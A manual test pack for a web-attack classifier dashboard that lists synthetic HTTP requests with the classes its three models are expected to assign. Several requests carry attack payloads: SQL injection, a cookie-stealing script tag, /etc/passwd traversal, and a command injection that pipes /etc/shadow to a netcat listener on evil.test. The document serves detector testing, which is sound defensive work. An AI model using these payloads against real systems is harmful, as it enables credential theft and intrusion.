# Prism manual test pack

Requests to paste into **Testing Lab** and a CSV for **Bulk Analysis**. Every request is synthetic and uses a reserved `.test` host. `test.csv` holds the same 16 requests, so the two modes can be compared row by row.

The hand-written probes in `ML/probes/manual_probes_v1.json` are the source. Results below come from a real run of the three models in installation `ML/runs/m8-v7/install` (bundle `prism-wamm-v4`, feature schema 3 with calibrated scores), through manual analysis and bulk analysis with identical outcomes. The probes are not held-out data, so they show the pipeline and the placements work, not general accuracy.

## Start the demo

```powershell
.\scripts\start-demo-api.ps1
```
```powershell
.\scripts\start-demo-web.ps1
```

Open `http://127.0.0.1:3000`. The header and Overview should show all three models as trained and ready. Run `.\scripts\build-demo-web.ps1` first if the dashboard has never been built.

## Manual Analysis

Open **Testing Lab**, choose **Manual Analysis**, and paste the whole block (including the blank line at the end) into the editor. Analyze it with each model: Logistic Regression (LR), Decision Tree (DT) and ANN. Expected results use `class@confidence`. Confidence can differ by a rounding digit between runs.

- Set A: textbook requests, queries and bodies.
- Set B: requests in the WAMM capture style, with attacks in paths and cookies.
- Any request marked normal must show a normal verdict. Any other class must show malicious and create a linked alert.
#### A1. Search query string

Expected class: **normal**

```http
GET /shop/search?q=wireless+headphones&sort=price_asc&page=2 HTTP/1.1
Host: shop.example.test
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate

```

| Model | Observed |
| --- | --- |
| LR | normal@0.95 |
| DT | normal@1.00 |
| ANN | normal@1.00 |

#### A2. Form login

Expected class: **normal**

```http
POST /account/login HTTP/1.1
Host: shop.example.test
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate
Content-Type: application/x-www-form-urlencoded
Content-Length: 46

username=mariam.hassan&password=Tr0ub4dor%263

```

| Model | Observed |
| --- | --- |
| LR | normal@0.94 |
| DT | normal@1.00 |
| ANN | normal@0.99 |

#### A3. JSON address update

Expected class: **normal**

```http
PUT /api/orders/58213/address HTTP/1.1
Host: shop.example.test
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate
Content-Type: application/json
Content-Length: 101

{"street":"14 Nile Corniche","city":"Cairo","postal_code":"11511","country":"EG","notes":"Ring twice"}

```

| Model | Observed |
| --- | --- |
| LR | normal@0.94 |
| DT | normal@0.89 |
| ANN | normal@0.95 |

#### A4. Login bypass in the body

Expected class: **sql_injection**

```http
POST /account/login HTTP/1.1
Host: shop.example.test
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate
Content-Type: application/x-www-form-urlencoded
Content-Length: 53

username=admin'--&password=' OR '1'='1' --

```

| Model | Observed |
| --- | --- |
| LR | sql_injection@0.87 |
| DT | sql_injection@1.00 |
| ANN | sql_injection@1.00 |

#### A5. UNION SELECT in the query string

Expected class: **sql_injection**

```http
GET /products/view?id=7+UNION+SELECT+username,password_hash,NULL+FROM+users-- HTTP/1.1
Host: shop.example.test
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate

```

| Model | Observed |
| --- | --- |
| LR | sql_injection@0.99 |
| DT | sql_injection@1.00 |
| ANN | sql_injection@1.00 |

#### A6. Reflected script tag in the query string

Expected class: **cross_site_scripting**

```http
GET /blog/comments?author=<script>document.location='http://evil.test/c?'+document.cookie</script> HTTP/1.1
Host: shop.example.test
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate

```

| Model | Observed |
| --- | --- |
| LR | cross_site_scripting@0.72 |
| DT | cross_site_scripting@1.00 |
| ANN | cross_site_scripting@1.00 |

#### A7. Dot-dot traversal in the query string

Expected class: **path_traversal**

```http
GET /download?file=../../../../etc/passwd HTTP/1.1
Host: shop.example.test
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate

```

| Model | Observed |
| --- | --- |
| LR | path_traversal@0.91 |
| DT | path_traversal@1.00 |
| ANN | path_traversal@1.00 |

#### A8. Shell chaining in the body (either command-injection class is accepted)

Expected class: **os_command_injection or command_injection**

```http
POST /tools/ping HTTP/1.1
Host: shop.example.test
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate
Content-Type: application/x-www-form-urlencoded
Content-Length: 53

host=127.0.0.1;cat /etc/shadow | nc evil.test 4444

```

| Model | Observed |
| --- | --- |
| LR | os_command_injection@0.68 |
| DT | os_command_injection@1.00 |
| ANN | os_command_injection@1.00 |

#### BN1. Front page

Expected class: **normal**

```http
GET / HTTP/1.1
Host: www.example-news.test
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/96.0.4664.110 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Connection: keep-alive
Upgrade-Insecure-Requests: 1
Cache-Control: max-age=0

```

| Model | Observed |
| --- | --- |
| LR | normal@0.98 |
| DT | normal@1.00 |
| ANN | normal@1.00 |

#### BN2. WordPress post with cookie and referer

Expected class: **normal**

```http
GET /blog/2021/05/14/hello-world/ HTTP/1.1
Host: blog.example.test
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:70.0) Gecko/20100101 Firefox/70.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Connection: keep-alive
Upgrade-Insecure-Requests: 1
Cache-Control: max-age=0
Referer: http://blog.example.test/blog/
Cookie: wordpress_test_cookie=WP%20Cookie%20check; wp-settings-time-1=1620000000; PHPSESSID=3f1c2b9a8d7e6f5a4b3c2d1e0f9a8b7c

```

| Model | Observed |
| --- | --- |
| LR | normal@0.98 |
| DT | normal@1.00 |
| ANN | normal@1.00 |

#### BA1. UNION in a path segment

Expected class: **sql_injection**

```http
GET /blog/2021/05%27%29+UNION+ALL+SELECT+NULL%2CNULL%2CNULL%2CNULL%2CNULL--+-/14/hello-world/ HTTP/1.1
Host: blog.example.test
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:70.0) Gecko/20100101 Firefox/70.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Connection: keep-alive
Upgrade-Insecure-Requests: 1
Cache-Control: max-age=0
Cookie: wordpress_test_cookie=WP%20Cookie%20check; wp-settings-time-1=1620000000; PHPSESSID=3f1c2b9a8d7e6f5a4b3c2d1e0f9a8b7c

```

| Model | Observed |
| --- | --- |
| LR | sql_injection@1.00 |
| DT | sql_injection@1.00 |
| ANN | sql_injection@1.00 |

#### BA2. Time-based SQL injection in a path segment

Expected class: **sql_injection**

```http
GET /blog%22+and+0+in+%28select+sleep%2810%29+%29+--+/2021/05/14/hello-world/ HTTP/1.1
Host: blog.example.test
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:70.0) Gecko/20100101 Firefox/70.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Connection: keep-alive
Upgrade-Insecure-Requests: 1
Cache-Control: max-age=0
Cookie: wordpress_test_cookie=WP%20Cookie%20check; wp-settings-time-1=1620000000; PHPSESSID=3f1c2b9a8d7e6f5a4b3c2d1e0f9a8b7c

```

| Model | Observed |
| --- | --- |
| LR | sql_injection@1.00 |
| DT | sql_injection@1.00 |
| ANN | sql_injection@1.00 |

#### BA3. Encoded traversal in the path

Expected class: **path_traversal**

```http
GET /static/..%2f..%2f..%2f..%2f..%2fetc%2fpasswd HTTP/1.1
Host: blog.example.test
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:70.0) Gecko/20100101 Firefox/70.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Connection: keep-alive
Upgrade-Insecure-Requests: 1
Cache-Control: max-age=0
Cookie: wordpress_test_cookie=WP%20Cookie%20check; wp-settings-time-1=1620000000; PHPSESSID=3f1c2b9a8d7e6f5a4b3c2d1e0f9a8b7c

```

| Model | Observed |
| --- | --- |
| LR | path_traversal@0.96 |
| DT | path_traversal@1.00 |
| ANN | path_traversal@1.00 |

#### BA4. Script tag in a cookie

Expected class: **cross_site_scripting**

```http
GET /account/profile HTTP/1.1
Host: www.example-news.test
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/96.0.4664.110 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Connection: keep-alive
Upgrade-Insecure-Requests: 1
Cache-Control: max-age=0
Cookie: session=8c3f2a91d4e74b0e; display_name=%22%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E

```

| Model | Observed |
| --- | --- |
| LR | cross_site_scripting@0.95 |
| DT | cross_site_scripting@1.00 |
| ANN | cross_site_scripting@1.00 |

#### BA5. Pipe and ping in a cookie

Expected class: **os_command_injection**

```http
GET /account/profile HTTP/1.1
Host: www.example-news.test
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/96.0.4664.110 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Connection: keep-alive
Upgrade-Insecure-Requests: 1
Cache-Control: max-age=0
Cookie: session=8c3f2a91d4e74b0e; uid=1%7cping%20-n%2021%20127.0.0.1%7c

```

| Model | Observed |
| --- | --- |
| LR | os_command_injection@0.42 |
| DT | os_command_injection@0.99 |
| ANN | os_command_injection@1.00 |

#### BA6. Template expression markers in a cookie

Expected class: **server_side_template_injection**

```http
GET / HTTP/1.1
Host: www.example-news.test
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/96.0.4664.110 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Connection: keep-alive
Upgrade-Insecure-Requests: 1
Cache-Control: max-age=0
Cookie: session=8c3f2a91d4e74b0e; lang=en%7B%7B7*7%7D%7D; greeting=%24%7B7*7%7D

```

| Model | Observed |
| --- | --- |
| LR | server_side_template_injection@0.85 |
| DT | server_side_template_injection@1.00 |
| ANN | server_side_template_injection@1.00 |


## Bulk Analysis

1. Open **Testing Lab**, choose **Bulk Analysis** and upload [`docs/test.csv`](test.csv). It has the header `Full_HTTP_Request,Label` and 16 rows. `Label` is the reference class, so the run is also evaluated.
2. The validation summary should show 16 data records, 16 usable, 0 rejected and 16 eligible labels.
3. Start the run for each model in turn. Every run needs a fresh upload, because a validated file can be claimed once.
4. Each run should finish `completed` with 16 predicted and 16 saved.

Expected bulk results are the same as the manual table above, request by request:

| Model | Malicious / normal verdicts | Accuracy on the 16 labels |
| --- | --- | --- |
| LR | 11 malicious, 5 normal | 16 of 16 |
| DT | 11 malicious, 5 normal | 16 of 16 |
| ANN | 11 malicious, 5 normal | 16 of 16 |

LR is still the weakest model overall (held-out macro F1 0.467), and these 16 requests are not held-out data, so a clean sweep here is not a general accuracy claim. A bulk row that differs from its manual result for the same model is a bug.

## Extra checks

- **Line endings:** paste any request once as is, then again with Windows line endings. The verdict must not change.
- **History:** every analysis appears in Live Traffic & History and opens a detail page. Malicious rows link to an alert.
- **Bad input:** a CSV with a blank request cell must reject that record with `blank_request` and still run the rest.
- **Benchmark:** the Model Benchmark page should show bundle `prism-wamm-v4` and its held-out results (macro F1: LR 0.467, DT 0.764, ANN 0.743).
